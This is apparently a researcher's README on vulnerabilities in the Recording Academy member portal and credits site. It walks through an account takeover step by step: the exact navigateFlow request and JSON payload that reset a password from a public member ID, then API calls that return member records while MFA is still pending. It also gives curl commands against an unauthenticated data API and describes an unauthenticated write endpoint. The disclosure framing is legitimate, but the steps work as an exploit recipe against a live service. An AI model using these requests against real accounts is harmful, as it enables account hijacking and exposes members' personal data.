![status](https://img.shields.io/badge/status-published-red)
![reply](https://img.shields.io/badge/academy%20reply-none-black)
![rows](https://img.shields.io/badge/award%20rows-526-lightgrey)

# Recording Academy member portal

![proof](img/proof.svg)

A member's Academy ID is public. They put it on LinkedIn because the Academy
asks them to. Type that ID into the member portal's set-password flow along
with a new password and the password is now that. There is no token in this
flow, no email to the member, and nothing asks for the old password.

Then you log in with their email address. The site sends you to `/verify` for
MFA, which looks like a wall until you notice the session is already
authenticated and the UI API answers while that page is still open.

I did not finish MFA. The API answered anyway. That part is the actual bug.

```
Academy ID  ->  set-password  ->  password replaced
email       ->  /login        ->  /verify  (MFA screen)
                                   |
                                   +->  UI API still returns the record
```

## the reset

`POST /webruntime/api/services/data/v68.0/connect/interaction/runtime/navigateFlow`

```json
{
  "action": "NEXT",
  "serializedState": "<from startFlow>",
  "fields": [
    { "field": "AcademyId", "value": "<id>", "isVisible": true },
    { "field": "Password",  "value": "<new>", "isVisible": true }
  ],
  "uiElementVisited": true,
  "enableTrace": false,
  "lcErrors": {},
  "isBuilderDebug": false
}
```

A real ID returns `STARTED`. A made-up one returns `ERROR`. That difference is
free reconnaissance: the flow also tells you which IDs are real. Send the same
call again with `"action": "FINISH"` and the password is written.

The `fields` key is the annoying part. Older code and older writeups send
`screenInputVariables`, which the current runtime rejects with a parser error.

## the MFA screen

```
GET /webruntime/api/apex/execute?...method=getUserInfo
GET /webruntime/api/services/data/v68.0/ui-api/records/<id>?fields=...
```

Email, phone, street, city, state, postal code, country, company, `ContactId`,
`AccountId`, and `Voting_Access__c`. The last one tells you whether that member
can vote in the current cycle.

`Voting_Access__c` is a string and it is not enough on its own. Two accounts I
tested both said `TRA Voting`. Only one of them had `Audience_TRA_Voting__c` and
`Audience_TRA_Voting_Access__c` set to true. The booleans are the real answer.

## the open database

Different host, same organisation, no authentication:

```bash
curl -s https://credits.recordingacademy.com/api/history/102 | jq length
# 526

curl -s https://credits.recordingacademy.com/api/history/102 | jq '.[0]'
```

```json
{
  "categoryNumber": 1,
  "categoryName": "Record Of The Year",
  "nomineeOrder": 1,
  "artistName": "...",
  "title": "...",
  "labelName": "...",
  "displayLine3": "producer; engineers/mixers; mastering engineer",
  "isWinner": false
}
```

102 is the 69th GRAMMY Awards. 100 categories and 526 rows with the full credit
line for every nominee. Every show back to 1958 is served the same way.

The exact response is saved in `data/history_102.json` if you'd rather read it
than run it. 331 KB, taken 2026-12-11.

`isWinner` is false on all 526 rows right now because the votes have not been
counted. When they are counted this endpoint will know before the broadcast
does. I've been polling it hourly.

## the write endpoint

```
POST /api/creditclaim/
```

No auth, no CSRF token, no origin check. It takes a credit correction and
returns `creditClaimId` with `creditClaimHash`. The amount, `totalCost`, is
calculated in the browser from a price table the API also hands out for free.
Whether the server rechecks that number I did not test, because testing it
means writing a row into their production database.

## what I did not do

No vote was cast. No password was changed outside accounts used for this
writeup. There is no personal data in this repository, and no winner list,
because the winner list does not exist yet.

## disclosure

Reported with reproduction steps. No reply so far. The exact text is in
`disclosure.md`.

## tools

`tools/credits_api.py` dumps the award history, diffs it against the last
snapshot and prints anything that changed including winner flags.
`tools/grammy_recon.py` maps the estate. Neither one writes anything.

---

<sub>members.grammy.com / credits.recordingacademy.com, 2027</sub>
